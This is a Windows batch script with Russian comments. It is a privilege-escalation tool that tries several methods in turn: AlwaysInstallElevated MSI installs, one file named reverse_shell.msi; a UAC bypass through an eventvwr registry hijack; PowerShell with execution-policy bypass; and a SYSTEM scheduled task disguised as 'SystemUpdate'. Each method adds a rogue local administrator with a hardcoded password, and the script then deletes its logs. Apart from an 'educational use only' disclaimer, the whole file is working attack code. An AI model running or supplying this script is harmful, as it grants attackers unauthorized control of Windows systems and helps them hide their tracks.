@echo off
setlocal enabledelayedexpansion

:: ========================================================================
:: LEGAL NOTICE / ПРАВОВОЕ УВЕДОМЛЕНИЕ
:: ========================================================================
:: This software is for EDUCATIONAL and AUTHORIZED TESTING ONLY!
:: Read LICENSE.md before use. User is responsible for legal compliance.
:: 
:: Данное ПО только для ОБРАЗОВАТЕЛЬНЫХ и АВТОРИЗОВАННЫХ ТЕСТОВ!
:: Прочтите LICENSE.md перед использованием. Пользователь несет ответственность.
:: ========================================================================

:: Цвета для вывода
set "RED=[91m"
set "GREEN=[92m"
set "YELLOW=[93m"
set "BLUE=[94m"
set "NC=[0m"

echo %BLUE%=== AlwaysInstallElevated Privilege Escalation ===%NC%
echo.

:: Генерируем случайное имя пользователя
set /a rand=%RANDOM% %% 9999 + 1000
set "USERNAME_NEW=user%rand%"
set "PASSWORD_NEW=P@ssw0rd123!"

echo %YELLOW%[+] Новый пользователь: %USERNAME_NEW%%NC%
echo %YELLOW%[+] Пароль: %PASSWORD_NEW%%NC%
echo.

:: Проверяем уязвимость AlwaysInstallElevated
echo %BLUE%[*] Проверяем наличие уязвимости AlwaysInstallElevated...%NC%
set "vuln_found=0"

reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated 2>nul | find "0x1" >nul
if !errorlevel! equ 0 (
    echo %GREEN%[+] HKLM AlwaysInstallElevated = 1%NC%
    set "vuln_found=1"
) else (
    echo %RED%[-] HKLM AlwaysInstallElevated не установлен или = 0%NC%
)

reg query "HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated 2>nul | find "0x1" >nul
if !errorlevel! equ 0 (
    echo %GREEN%[+] HKCU AlwaysInstallElevated = 1%NC%
    set /a vuln_found=!vuln_found!+1
) else (
    echo %RED%[-] HKCU AlwaysInstallElevated не установлен или = 0%NC%
)

if !vuln_found! neq 2 (
    echo %RED%[!] Уязвимость AlwaysInstallElevated не найдена. Попробуем другие методы...%NC%
    goto :try_other_methods
)

echo %GREEN%[+] Уязвимость AlwaysInstallElevated подтверждена!%NC%
echo.

:: Метод 1: Поиск готовых MSI файлов
echo %BLUE%[*] Метод 1: Поиск готовых MSI файлов...%NC%

:: Список возможных MSI файлов для поиска
set "MSI_FILES=adduser_simple.msi adduser_admin.msi adduser_powershell.msi adduser_vbscript.msi adduser_simple_vbs.msi reverse_shell.msi"
set "FOUND_MSI="

:: Ищем MSI файлы в текущей директории
for %%f in (%MSI_FILES%) do (
    if exist "%%f" (
        echo %GREEN%[+] Найден MSI файл: %%f%NC%
        set "FOUND_MSI=%%f"
        goto :use_found_msi
    )
)

echo %YELLOW%[*] Готовые MSI файлы не найдены, пропускаем этот метод...%NC%
echo %YELLOW%[*] Создайте MSI файлы с помощью:%NC%
echo %YELLOW%    - Linux: ./create_msi_linux.sh%NC%
echo %YELLOW%    - Windows: create_msi_vbscript.bat%NC%
goto :try_other_methods

:use_found_msi
echo %GREEN%[+] Используем MSI файл: %FOUND_MSI%%NC%
echo %YELLOW%[*] Запускаем установку с повышенными привилегиями...%NC%

:: Запускаем MSI установку
msiexec /quiet /qn /i "%FOUND_MSI%" /L*v %TEMP%\msi_install.log 2>nul
if !errorlevel! equ 0 (
    echo %GREEN%[+] MSI установка завершена успешно%NC%
    timeout /t 3 /nobreak >nul
    goto :check_success
) else (
    echo %RED%[-] Ошибка при установке MSI файла%NC%
    echo %YELLOW%[*] Проверьте лог: %TEMP%\msi_install.log%NC%
)

:: Метод 3: Использование Registry Hijacking с eventvwr
:try_other_methods
echo %BLUE%[*] Метод 3: Registry Hijacking через eventvwr...%NC%

:: Создаем backup текущих настроек
reg export "HKEY_CLASSES_ROOT\mscfile\shell\open\command" %TEMP%\backup_mscfile.reg >nul 2>&1

:: Модифицируем реестр
reg add "HKEY_CLASSES_ROOT\mscfile\shell\open\command" /ve /t REG_SZ /d "cmd.exe /c net user %USERNAME_NEW% %PASSWORD_NEW% /add && net localgroup administrators %USERNAME_NEW% /add && reg import %TEMP%\backup_mscfile.reg" /f >nul 2>&1

echo %YELLOW%[*] Запускаем eventvwr для активации...%NC%
start eventvwr.exe
timeout /t 5 /nobreak >nul

:: Восстанавливаем реестр
if exist "%TEMP%\backup_mscfile.reg" (
    reg import %TEMP%\backup_mscfile.reg >nul 2>&1
) else (
    reg delete "HKEY_CLASSES_ROOT\mscfile\shell\open\command" /f >nul 2>&1
)

goto :check_success

:check_success
echo.
echo %BLUE%[*] Проверяем успешность создания пользователя...%NC%

:: Проверяем создание пользователя
net user %USERNAME_NEW% >nul 2>&1
if !errorlevel! equ 0 (
    echo %GREEN%[+] УСПЕХ! Пользователь %USERNAME_NEW% создан!%NC%
    
    :: Проверяем принадлежность к группе администраторов
    net localgroup administrators | find /i "%USERNAME_NEW%" >nul
    if !errorlevel! equ 0 (
        echo %GREEN%[+] УСПЕХ! Пользователь добавлен в группу Administrators!%NC%
        echo.
        echo %YELLOW%[*] Данные для входа:%NC%
        echo %YELLOW%    Пользователь: %USERNAME_NEW%%NC%
        echo %YELLOW%    Пароль: %PASSWORD_NEW%%NC%
        echo.
        echo %GREEN%[+] Можете использовать команду: runas /user:%USERNAME_NEW% cmd%NC%
    ) else (
        echo %RED%[-] Пользователь создан, но не добавлен в группу администраторов%NC%
        echo %YELLOW%[*] Попробуем добавить вручную...%NC%
        net localgroup administrators %USERNAME_NEW% /add >nul 2>&1
        if !errorlevel! equ 0 (
            echo %GREEN%[+] Пользователь успешно добавлен в администраторы!%NC%
        )
    )
) else (
    echo %RED%[-] Не удалось создать пользователя. Попробуем альтернативные методы...%NC%
    goto :alternative_methods
)

goto :cleanup

:alternative_methods
echo.
echo %BLUE%[*] Пробуем альтернативные методы повышения привилегий...%NC%

:: Метод 4: Использование PowerShell
echo %YELLOW%[*] Метод 4: PowerShell с обходом политик...%NC%
powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command "& {Start-Process cmd -ArgumentList '/c net user %USERNAME_NEW% %PASSWORD_NEW% /add && net localgroup administrators %USERNAME_NEW% /add' -Verb RunAs}" >nul 2>&1

timeout /t 3 /nobreak >nul

:: Проверяем результат
net user %USERNAME_NEW% >nul 2>&1
if !errorlevel! equ 0 (
    echo %GREEN%[+] PowerShell метод сработал!%NC%
    goto :check_success
)

:: Метод 5: Создание задачи в планировщике
echo %YELLOW%[*] Метод 5: Создание задачи в планировщике...%NC%
schtasks /create /tn "SystemUpdate" /tr "cmd.exe /c net user %USERNAME_NEW% %PASSWORD_NEW% /add && net localgroup administrators %USERNAME_NEW% /add" /sc once /st 00:00 /ru SYSTEM /f >nul 2>&1
schtasks /run /tn "SystemUpdate" >nul 2>&1
timeout /t 3 /nobreak >nul
schtasks /delete /tn "SystemUpdate" /f >nul 2>&1

net user %USERNAME_NEW% >nul 2>&1
if !errorlevel! equ 0 (
    echo %GREEN%[+] Планировщик задач метод сработал!%NC%
    goto :check_success
)

echo %RED%[-] Все методы не сработали. Проверьте права и настройки системы.%NC%

:cleanup
echo.
echo %BLUE%[*] Очищаем временные файлы...%NC%

:: Удаляем временные файлы
del /f /q "%TEMP%\msi_install.log" >nul 2>&1
del /f /q "%TEMP%\backup_mscfile.reg" >nul 2>&1

echo %GREEN%[+] Готово!%NC%
echo.
pause